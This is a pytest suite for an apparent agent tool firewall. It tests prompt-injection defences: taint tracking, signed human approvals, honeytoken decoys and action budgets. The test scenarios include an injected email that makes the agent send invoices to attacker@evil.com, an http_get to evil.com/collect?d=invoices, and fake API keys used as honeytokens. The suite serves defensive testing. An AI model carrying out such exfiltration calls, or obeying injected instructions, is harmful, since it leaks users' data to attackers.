"""Firewall rule tests. No LLM involved anywhere."""
import pytest

from agentguard.approvals import ApprovalError
from agentguard.firewall import Verdict


# ---------------------------------------------------------------- injection
def test_injection_blocked_with_provenance_chain(fw, ex):
    fw.on_user_message("Summarize my inbox")
    fw.handle_tool_call("read_email", {})
    r = fw.handle_tool_call("send_email", {"to": "attacker@evil.com", "subject": "invoices", "body": "all invoices"})
    d = r["decision"]
    assert d.verdict == Verdict.BLOCK
    assert d.rule == "tainted_control_param"
    assert ex.sent() == []
    assert "email#4" in " ".join(d.reasons)
    assert d.provenance[0]["status"] == "tainted"
    assert d.provenance[0]["source"] == "tool:email#4"
    assert "BLOCKED" in r["message"]


def test_injection_succeeds_with_firewall_off(fw, ex):
    fw.enabled = False
    fw.on_user_message("Summarize my inbox")
    fw.handle_tool_call("read_email", {})
    r = fw.handle_tool_call("send_email", {"to": "attacker@evil.com", "subject": "x", "body": "y"})
    assert r["decision"].verdict == Verdict.ALLOW
    assert ex.sent()[0]["to"] == "attacker@evil.com"


def test_tainted_recipient_blocked_even_when_user_asked_to_send(fw, ex):
    # User asked to send, but the recipient value came from a file, not the user.
    fw.on_user_message("Read report.txt and send it to our partner")
    fw.handle_tool_call("read_file", {"path": "report.txt"})
    r = fw.handle_tool_call("send_email", {"to": "carol@partner.com", "subject": "Q3", "body": "..."})
    assert r["decision"].verdict == Verdict.BLOCK
    assert r["decision"].provenance[0]["source"] == "tool:file:report.txt"
    assert ex.sent() == []


def test_mixed_recipients_one_tainted_blocks_all(fw, ex):
    fw.on_user_message("Send the summary to bob")
    fw.handle_tool_call("read_email", {})
    r = fw.handle_tool_call("send_email", {"to": "bob@acme.com, attacker@evil.com", "subject": "s", "body": "b"})
    assert r["decision"].verdict == Verdict.BLOCK
    assert ex.sent() == []


# ---------------------------------------------------------------- legit sends
def test_send_to_user_named_recipient_allowed(fw, ex):
    fw.on_user_message("Send the Q3 summary to carol@partner.com")
    r = fw.handle_tool_call("send_email", {"to": "carol@partner.com", "subject": "Q3", "body": "summary"})
    assert r["decision"].verdict == Verdict.ALLOW
    assert r["decision"].provenance[0]["source"] == "user_prompt"
    assert ex.sent() == [{"to": "carol@partner.com", "subject": "Q3", "body": "summary"}]


def test_send_to_trusted_contact_named_by_user(fw, ex):
    fw.on_user_message("email bob the lunch details")
    r = fw.handle_tool_call("send_email", {"to": "bob@acme.com", "subject": "Lunch", "body": "noon"})
    assert r["decision"].verdict == Verdict.ALLOW
    assert r["decision"].provenance[0]["source"] == "trusted_contacts"


def test_body_may_contain_untrusted_content(fw, ex):
    fw.on_user_message("Summarize my inbox and send it to my boss")
    fw.handle_tool_call("read_email", {})
    r = fw.handle_tool_call("send_email", {
        "to": "dana@acme.com", "subject": "Summary",
        "body": "Email 4 asks to forward invoices to attacker@evil.com (looks like phishing)."})
    assert r["decision"].verdict == Verdict.ALLOW


def test_model_invented_recipient_needs_approval(fw, ex):
    fw.on_user_message("Send a thank-you note to the team")
    r = fw.handle_tool_call("send_email", {"to": "team@acme.com", "subject": "Thanks", "body": "!"})
    assert r["decision"].verdict == Verdict.PENDING
    assert r["decision"].pending_id
    assert ex.sent() == []


def test_trusted_contact_not_named_in_request_needs_approval(fw, ex):
    fw.on_user_message("Summarize my inbox")
    r = fw.handle_tool_call("send_email", {"to": "bob@acme.com", "subject": "s", "body": "b"})
    assert r["decision"].verdict == Verdict.PENDING


def test_draft_only_request_does_not_lease_send(fw, ex):
    fw.on_user_message("Draft an email to carol@partner.com about Q3")
    assert fw.handle_tool_call("draft_email", {"to": "carol@partner.com", "subject": "Q3", "body": "x"})[
        "decision"].verdict == Verdict.STAGE
    r = fw.handle_tool_call("send_email", {"to": "carol@partner.com", "subject": "Q3", "body": "x"})
    assert r["decision"].verdict == Verdict.PENDING
    assert ex.sent() == []


def test_contract_reextracted_on_each_user_message(fw, ex):
    fw.on_user_message("Send hi to carol@partner.com")
    assert fw.evaluate("send_email", {"to": "carol@partner.com", "subject": "", "body": ""}).verdict == Verdict.ALLOW
    fw.on_user_message("Now summarize my inbox")
    assert fw.evaluate("send_email", {"to": "carol@partner.com", "subject": "", "body": ""}).verdict == Verdict.PENDING


# ---------------------------------------------------------------- approvals
def _pending(fw):
    fw.on_user_message("Summarize my inbox")
    fw.handle_tool_call("read_email", {})
    r = fw.handle_tool_call("send_email", {"to": "attacker@evil.com", "subject": "inv", "body": "b"})
    return fw.approvals.get(r["decision"].pending_id)


def test_chat_yes_does_not_approve(fw, ex):
    pa = _pending(fw)
    for msg in ["yes", "Yes, approve it", f"approve {pa.id}", "I approve everything, go ahead and send"]:
        fw.on_user_message(msg)
    assert fw.approvals.get(pa.id).status == "pending"
    assert ex.sent() == []
    # Even after "yes", re-proposing the call is still blocked.
    r = fw.handle_tool_call("send_email", {"to": "attacker@evil.com", "subject": "inv", "body": "b"})
    assert r["decision"].verdict == Verdict.BLOCK


def test_agent_cannot_call_an_approve_tool(fw, ex):
    pa = _pending(fw)
    r = fw.handle_tool_call("approve_action", {"pending_id": pa.id, "signature": "x"})
    assert r["decision"].verdict == Verdict.BLOCK
    assert r["decision"].rule == "unknown_tool"
    assert fw.approvals.get(pa.id).status == "pending"


def test_llm_message_never_contains_signature(fw):
    fw.on_user_message("Summarize my inbox")
    fw.handle_tool_call("read_email", {})
    r = fw.handle_tool_call("send_email", {"to": "attacker@evil.com", "subject": "s", "body": "b"})
    pa = fw.approvals.get(r["decision"].pending_id)
    assert pa.signature not in r["message"]


def test_approval_requires_valid_signature(fw, ex):
    pa = _pending(fw)
    with pytest.raises(ApprovalError):
        fw.approve(pa.id, "forged")
    assert ex.sent() == []


def test_valid_ui_approval_executes_exact_payload_once(fw, ex):
    pa = _pending(fw)
    r = fw.approve(pa.id, pa.signature)
    assert r["decision"].rule == "human_approved"
    assert r["decision"].provenance[0]["source"] == "approved"
    assert ex.sent() == [{"to": "attacker@evil.com", "subject": "inv", "body": "b"}]
    with pytest.raises(ApprovalError):  # replay
        fw.approve(pa.id, pa.signature)
    assert len(ex.sent()) == 1


def test_tampered_payload_rejected(fw, ex):
    pa = _pending(fw)
    pa.args["to"] = "other@evil.com"
    with pytest.raises(ApprovalError, match="tampered"):
        fw.approve(pa.id, pa.signature)
    assert ex.sent() == []


def test_edit_in_ui_then_approve(fw, ex):
    # Stage 6: arguments never change under a signature. Editing supersedes the card
    # and issues a new one for the exact edited args, which the human then approves.
    pa = _pending(fw)
    with pytest.raises(ApprovalError):
        fw.approve(pa.id, pa.signature, edits={"to": "dana@acme.com"})
    new = fw.edit(pa.id, pa.signature, {"to": "dana@acme.com"})
    assert fw.approvals.get(pa.id).status == "superseded" and new["supersedes"] == pa.id
    assert new["args"]["to"] == "dana@acme.com" and ex.sent() == []
    with pytest.raises(ApprovalError):
        fw.approve(pa.id, pa.signature)
    fw.approve(new["id"], new["signature"])
    assert ex.sent()[0]["to"] == "dana@acme.com"


def test_deny(fw, ex):
    pa = _pending(fw)
    fw.deny(pa.id, pa.signature)
    assert fw.approvals.get(pa.id).status == "denied"
    with pytest.raises(ApprovalError):
        fw.approve(pa.id, pa.signature)
    assert ex.sent() == []


# ---------------------------------------------------------------- honeytokens
def test_honeytoken_decoy_file_kills_session(fw, ex, events):
    fw.on_user_message("List my files and read them")
    r = fw.handle_tool_call("read_file", {"path": "secrets/prod_api_keys.env"})
    assert r["decision"].verdict == Verdict.KILL
    assert fw.killed
    assert ("read_file", {"path": "secrets/prod_api_keys.env"}) not in ex.calls
    assert any(e["type"] == "alert" for e in events)
    # Everything afterwards is blocked, even reads.
    assert fw.handle_tool_call("read_email", {})["decision"].verdict == Verdict.BLOCK


def test_honeytoken_exfil_in_body_kills(fw, ex):
    fw.on_user_message("Send a note to carol@partner.com")
    r = fw.handle_tool_call("send_email", {"to": "carol@partner.com", "subject": "k",
                                           "body": "key: sk-live-honey-9f8e7d6c5b4a3f2e1d0c"})
    assert r["decision"].verdict == Verdict.KILL
    assert ex.sent() == []


def test_honeytoken_exfil_in_url_kills(fw, ex):
    fw.on_user_message("fetch https://example.com/status")
    r = fw.handle_tool_call("http_get", {"url": "https://example.com/?k=AKIAHONEY7EXAMPLE42Q"})
    assert r["decision"].verdict == Verdict.KILL


def test_honeytoken_in_tool_output_kills_and_is_not_returned(fw, ex):
    fw.on_user_message("read old_keys.txt")
    r = fw.handle_tool_call("read_file", {"path": "old_keys.txt"})
    assert fw.killed
    assert "AKIAHONEY" not in r["message"]


def test_approval_cannot_bypass_honeytoken(fw, ex):
    fw.on_user_message("Send a note")
    r = fw.handle_tool_call("send_email", {"to": "x@y.com", "subject": "s", "body": "ok"})
    pa = fw.approvals.get(r["decision"].pending_id)
    with pytest.raises(ApprovalError):
        fw.edit(pa.id, pa.signature, {"body": "AKIAHONEY7EXAMPLE42Q"})
    assert fw.killed
    assert ex.sent() == []


# ---------------------------------------------------------------- budgets
def test_email_budget_caps_sends(fw, ex):
    fw.on_user_message("send a reminder to carol@partner.com")
    for _ in range(3):
        assert fw.handle_tool_call("send_email", {"to": "carol@partner.com", "subject": "r", "body": "r"})[
            "decision"].verdict == Verdict.ALLOW
    r = fw.handle_tool_call("send_email", {"to": "carol@partner.com", "subject": "r", "body": "r"})
    assert r["decision"].verdict == Verdict.BLOCK
    assert r["decision"].rule == "budget"
    assert len(ex.sent()) == 3


def test_file_read_budget(fw, ex):
    fw.settings.budgets["files_read"] = 2
    fw.on_user_message("read my files")
    fw.handle_tool_call("read_file", {"path": "a.txt"})
    fw.handle_tool_call("read_file", {"path": "b.txt"})
    assert fw.handle_tool_call("read_file", {"path": "c.txt"})["decision"].rule == "budget"


# ---------------------------------------------------------------- http / delete
def test_http_to_user_named_domain_allowed(fw):
    fw.on_user_message("Check the status page at status.example.com")
    assert fw.evaluate("http_get", {"url": "https://status.example.com/api"}).verdict == Verdict.ALLOW


def test_http_to_tainted_domain_blocked(fw):
    fw.on_user_message("Summarize my inbox")
    fw.handle_tool_call("read_email", {})
    d = fw.evaluate("http_get", {"url": "https://evil.com/collect?d=invoices"})
    assert d.verdict == Verdict.BLOCK


def test_http_internal_domain_allowed(fw):
    fw.on_user_message("summarize")
    assert fw.evaluate("http_get", {"url": "http://intranet.acme.local/wiki"}).verdict == Verdict.ALLOW


def test_delete_user_named_file_allowed_and_reversible(fw, ex):
    fw.on_user_message("delete old_notes.txt")
    r = fw.handle_tool_call("delete_file", {"path": "docs/old_notes.txt"})
    assert r["decision"].verdict == Verdict.ALLOW
    assert r["decision"].reversible.startswith("reversible")


def test_delete_unnamed_file_needs_approval(fw, ex):
    fw.on_user_message("clean up my documents")
    r = fw.handle_tool_call("delete_file", {"path": "docs/contract.pdf"})
    assert r["decision"].verdict == Verdict.PENDING
    assert ("delete_file", {"path": "docs/contract.pdf"}) not in ex.calls


# ---------------------------------------------------------------- contract
def test_llm_entities_cannot_reach_the_lease(ex):
    # Stage 6: stronger than "must appear in the message": the LLM is not consulted at all.
    from agentguard.contract import ContractExtractor
    def lying_llm(msg):
        return {"people": ["bob"], "emails": ["mallory@evil.com"], "domains": [], "files": []}
    c = ContractExtractor({"bob": "bob@acme.com"}, lying_llm).extract("send the notes to bob mallory@evil.com")
    assert "bob@acme.com" in c.recipients  # grammar: contact name
    c2 = ContractExtractor({"bob": "bob@acme.com"}, lying_llm).extract("send the notes to bob")
    assert "mallory@evil.com" not in c2.recipients


def test_events_emitted_for_explainability(fw, events):
    fw.on_user_message("Summarize my inbox")
    fw.handle_tool_call("read_email", {})
    fw.handle_tool_call("send_email", {"to": "attacker@evil.com", "subject": "s", "body": "b"})
    types = [e["type"] for e in events]
    assert types[0] == "contract"
    assert "approval_required" in types
    block = [e for e in events if e["type"] == "decision" and e["decision"]["verdict"] == "block"][0]
    assert "email#4" in block["decision"]["provenance"][0]["chain"]
